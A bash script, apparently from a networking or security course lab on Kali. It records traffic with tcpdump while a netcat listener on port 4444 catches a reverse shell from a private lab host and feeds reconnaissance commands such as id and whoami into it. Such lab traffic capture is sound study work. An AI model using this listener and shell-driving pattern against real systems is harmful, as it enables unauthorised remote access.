#!/bin/bash
# Kali: capture on the lab interface while a netcat listener takes a shell from the target
T=192.168.175.135
IFACE=$(ip -o route get $T | sed -n 's/.* dev \([^ ]*\).*/\1/p')
echo "lab_interface=$IFACE"
sudo pkill -f "nc -lvnp 4444" 2>/dev/null
sudo pkill -INT tcpdump 2>/dev/null; sleep 2
sudo rm -f /home/kali/cne417/pcaps/part1-netcat.pcap
rm -f /tmp/part1-netcat.txt
sudo nohup tcpdump -i "$IFACE" -s 0 -U -w /home/kali/cne417/pcaps/part1-netcat.pcap > /tmp/tcpdump-netcat.log 2>&1 &
sleep 4
( sleep 20; printf 'id\n'; sleep 2; printf 'hostname\n'; sleep 2; printf 'uname -a\n'; sleep 2; printf 'whoami\n'; sleep 2; printf 'exit\n' ) | sudo nc -lvnp 4444 > /tmp/part1-netcat.txt 2>&1 &
for i in $(seq 1 25); do ss -ltn 2>/dev/null | grep -q ':4444' && { echo "listener up after ${i}s"; break; }; sleep 1; done
ss -ltn 2>/dev/null | grep ':4444' || echo "LISTENER_NOT_UP"
sleep 60
sudo pkill -INT tcpdump 2>/dev/null; sleep 4
sudo chown kali:kali /home/kali/cne417/pcaps/part1-netcat.pcap
echo "--- what the listener received"
cat /tmp/part1-netcat.txt
capinfos /home/kali/cne417/pcaps/part1-netcat.pcap 2>/dev/null | head -12
